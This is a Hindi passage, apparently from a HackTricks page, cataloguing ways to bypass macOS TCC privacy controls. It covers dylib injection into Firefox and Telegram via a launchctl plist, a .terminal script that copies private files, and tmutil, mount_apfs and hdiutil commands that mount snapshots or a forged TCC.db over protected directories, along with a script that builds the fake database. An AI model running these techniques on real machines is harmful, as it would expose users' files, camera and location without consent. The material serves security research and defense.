Core Media I/O के ज़रिए कैमरा स्ट्रीम खोलने वाले सिस्टम ऐप्लिकेशन (**`kTCCServiceCamera`** वाले ऐप्स) `/Library/CoreMediaIO/Plug-Ins/DAL` में मौजूद इन प्लग-इन को **प्रोसेस के अंदर लोड करते हैं** (यह SIP द्वारा प्रतिबंधित नहीं है)।

वहाँ आम **कंस्ट्रक्टर** वाली लाइब्रेरी रखने भर से **कोड इंजेक्ट** हो जाएगा।

Apple के कई ऐप्लिकेशन इस तरह असुरक्षित थे।

### <span class="translation-source-anchor" id="firefox"></span>फ़ायरफ़ॉक्स

Firefox ऐप्लिकेशन के पास `com.apple.security.cs.disable-library-validation` और `com.apple.security.cs.allow-dyld-environment-variables` entitlements थे:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

इसे आसानी से कैसे exploit करें, इसकी अधिक जानकारी के लिए [**मूल रिपोर्ट देखें**](https://wojciechregula.blog/post/how-to-rob-a-firefox/)।<sup>[[14]](#references)</sup>

### CVE-2020-10006

बाइनरी `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` के पास **`com.apple.private.tcc.allow`** और **`com.apple.security.get-task-allow`** entitlements थे, जिनकी मदद से प्रोसेस के अंदर कोड इंजेक्ट करके TCC विशेषाधिकारों का इस्तेमाल किया जा सकता था।

### CVE-2023-26818 - Telegram

Telegram के पास **`com.apple.security.cs.allow-dyld-environment-variables`** और **`com.apple.security.cs.disable-library-validation`** एंटाइटलमेंट थे, इसलिए इसका दुरुपयोग करके **इसकी अनुमतियों तक पहुँच** पाना संभव था, जैसे कैमरे से रिकॉर्डिंग करना। आप [**राइटअप में पेलोड ढूँढ़ सकते हैं**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)।<sup>[[15]](#references)</sup>

ध्यान दें कि लाइब्रेरी लोड करने के लिए एनवायरनमेंट वैरिएबल का उपयोग कैसे किया जाता है। इस लाइब्रेरी को इंजेक्ट करने के लिए एक **कस्टम plist** बनाई गई और इसे लॉन्च करने के लिए **`launchctl`** का उपयोग किया गया:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>open इनवोकेशन के ज़रिए

सैंडबॉक्स में रहते हुए भी **`open`** को इनवोक करना संभव है

### <span class="translation-source-anchor" id="terminal-scripts"></span>टर्मिनल स्क्रिप्ट

टर्मिनल को **पूर्ण डिस्क एक्सेस (FDA)** देना काफ़ी आम है, कम-से-कम तकनीकी लोगों द्वारा इस्तेमाल किए जाने वाले कंप्यूटरों में। इसके ज़रिए **`.terminal`** स्क्रिप्ट को इनवोक करना भी संभव है।

**`.terminal`** स्क्रिप्ट plist फ़ाइलें होती हैं, जैसे यह फ़ाइल, जिसमें निष्पादित करने के लिए कमांड **`CommandString`** कुंजी में होती है:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

कोई एप्लिकेशन /tmp जैसी जगह पर टर्मिनल स्क्रिप्ट लिख सकता है और इसे इस तरह के कमांड से लॉन्च कर सकता है:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>माउंट करके

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC बायपास और विशेषाधिकार वृद्धि

**कोई भी उपयोगकर्ता** (यहाँ तक कि बिना विशेषाधिकार वाले उपयोगकर्ता भी) Time Machine स्नैपशॉट बना और माउंट कर सकता है और उस स्नैपशॉट की **सभी फ़ाइलों तक पहुँच** सकता है।\
इसके लिए **एकमात्र आवश्यक विशेषाधिकार** यह है कि उपयोग किए गए एप्लिकेशन (जैसे `Terminal`) को **पूर्ण डिस्क एक्सेस** (FDA) की अनुमति (`kTCCServiceSystemPolicyAllfiles`) मिली हो, जिसे किसी एडमिन द्वारा देना आवश्यक है।<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

अधिक विस्तृत व्याख्या [**मूल रिपोर्ट में मिल सकती है**](https://theevilbit.github.io/posts/cve_2020_9771/)**।**<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 और CVE-2021-30808 - TCC फ़ाइल पर माउंट करना

भले ही TCC DB फ़ाइल सुरक्षित थी, फिर भी एक नई TCC.db फ़ाइल को **डायरेक्टरी पर माउंट करना** संभव था:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

[**मूल राइटअप**](https://theevilbit.github.io/posts/cve-2021-30808/) में **पूरा एक्सप्लॉइट** देखें।<sup>[[21]](#references)</sup>

### CVE-2024-40855

जैसा कि [मूल राइटअप](https://www.kandji.io/blog/macos-audit-story-part2) में बताया गया है, इस CVE में `diskarbitrationd` का दुरुपयोग किया गया।<sup>[[16]](#references)</sup>

सार्वजनिक `DiskArbitration` फ़्रेमवर्क का `DADiskMountWithArgumentsCommon` फ़ंक्शन सुरक्षा जाँच करता था। हालाँकि, `diskarbitrationd` को सीधे कॉल करके इसे बायपास करना संभव है, और इस तरह पाथ में `../` एलिमेंट और सिमलिंक का उपयोग किया जा सकता है।

इससे हमलावर किसी भी स्थान पर मनमाने ढंग से माउंट कर सकता था, यहाँ तक कि TCC डेटाबेस के ऊपर भी, क्योंकि `diskarbitrationd` के पास `com.apple.private.security.storage-exempt.heritable` एंटाइटलमेंट था।

### <span class="translation-source-anchor" id="asr"></span>एएसआर

**`/usr/sbin/asr`** टूल पूरे डिस्क को कॉपी करके किसी दूसरी जगह माउंट करने देता था और इस तरह TCC सुरक्षा को बायपास करता था।

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - लोकेशन सेवाएँ

लोकेशन सर्विसेज़ अन्य सेवाओं की तरह TCC डेटाबेस में **नहीं** रखी जातीं। इनका प्रबंधन `locationd` करता है, जो अपनी अलग अनुमति-सूची **`/var/db/locationd/clients.plist`** में रखता है:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

हर प्रविष्टि क्लाइंट (बंडल ID या एक्ज़ीक्यूटेबल पाथ) के आधार पर होती है और उसमें `Authorized`, `BundleId`, `Executable` और `Registered` जैसे फ़ील्ड होते हैं।<sup>[[4]](#references)</sup>

`clients.plist` फ़ाइल स्वयं Sandbox/TCC द्वारा सुरक्षित है और इसे रूट के रूप में भी संपादित नहीं किया जा सकता—लेकिन **`/var/db/locationd/` डायरेक्टरी को माउंट करने से सुरक्षित नहीं किया गया था**। इसलिए, रूट के रूप में चल रहा हमलावर अपनी `clients.plist` (जिसमें उसके बाइनरी को `Authorized` चिह्नित किया गया हो) वाली डिस्क इमेज बना सकता था, उसे डायरेक्टरी पर माउंट कर सकता था, और फिर `locationd` को रीस्टार्ट करके जाली अनुमति-सूची लागू कर सकता था।<sup>[[3]](#references)</sup>

> [!TIP]
> यह ऊपर बताए गए `hdiutil`/`mount` TCC बाईपास जैसा ही तरीका है: *फ़ाइल* सुरक्षित है, लेकिन वह जिस *डायरेक्टरी में रखी है* वह सुरक्षित नहीं है, इसलिए फ़ाइल के बजाय पूरी डायरेक्टरी को बदल दिया जाता है।

## <span class="translation-source-anchor" id="by-startup-apps"></span>स्टार्टअप ऐप्स के ज़रिए


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>grep के ज़रिए

कई मौकों पर फ़ाइलें ईमेल, फ़ोन नंबर, संदेश जैसी संवेदनशील जानकारी असुरक्षित स्थानों पर संग्रहित करती हैं (जिसे Apple में भेद्यता माना जाता है)।

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>सिंथेटिक क्लिक

यह अब काम नहीं करता, लेकिन [**पहले करता था**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

[**CoreGraphics इवेंट्स**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf) का उपयोग करने का एक और तरीका:<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [CVE-2020–9934: macOS Transparency, Consent, and Control (TCC) फ़्रेमवर्क को बाईपास करना](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [macOS TCC उपयोगकर्ता गोपनीयता सुरक्षा को संयोगवश और जान-बूझकर बाईपास करना](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - TCC लोकेशन सर्विसेज़ बाईपास (मूल रिपोर्ट)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [कारमेन सैनडिएगो दुनिया में कहाँ है: macOS पर लोकेशन सर्विसेज़ का दुरुपयोग](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: TCC बाईपास iCloud से डेटा चुराता है](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (SQLITE_ENABLE_SQLLOG पर्यावरण चर)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - DYLD एनवायरनमेंट वेरिएबल्स की अनुमति देने वाला एंटाइटलमेंट](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - नोटरीकरण: हार्डन्ड रनटाइम](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [XCSSET मैलवेयर में ज़ीरो-डे TCC बाईपास का पता चला](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "आपके Mac पर जो होता है, क्या वह Apple के iCloud पर रहता है?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [macOS की नई भेद्यता, "powerdir," से उपयोगकर्ता के डेटा तक अनधिकृत पहुँच मिल सकती है](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [होम डायरेक्टरी बदलना और TCC को बाईपास करना, उर्फ़ CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [संगीत चलाकर TCC को बाईपास करना, उर्फ़ CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [फ़ायरफ़ॉक्स को कैसे लूटें](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - macOS में Telegram के ज़रिए TCC को बायपास करना](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Apple की कमज़ोरियों का पता लगाना: diskarbitrationd और storagekitd ऑडिट भाग 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: सिंथेटिक क्लिक और CoreGraphics इवेंट टैप्स](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - अवधारणा का प्रमाण](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - OS X पर पर्यावरण चर सेट करना](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: mount_apfs से TCC को बायपास करना और विशेषाधिकार बढ़ाना](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: TCC डेटाबेस पर माउंट करके TCC को बायपास करना](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [macOS के गोपनीयता तंत्रों को बायपास करने के 20+ तरीके](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [TCC के विरुद्ध शानदार जीत - आपके macOS गोपनीयता तंत्रों को बायपास करने के 20+ नए तरीके](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Spotlight से Apple Intelligence तक — macOS AI को ऊर्जा देने वाला डेटा चुराने के लिए 0day का दुरुपयोग](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
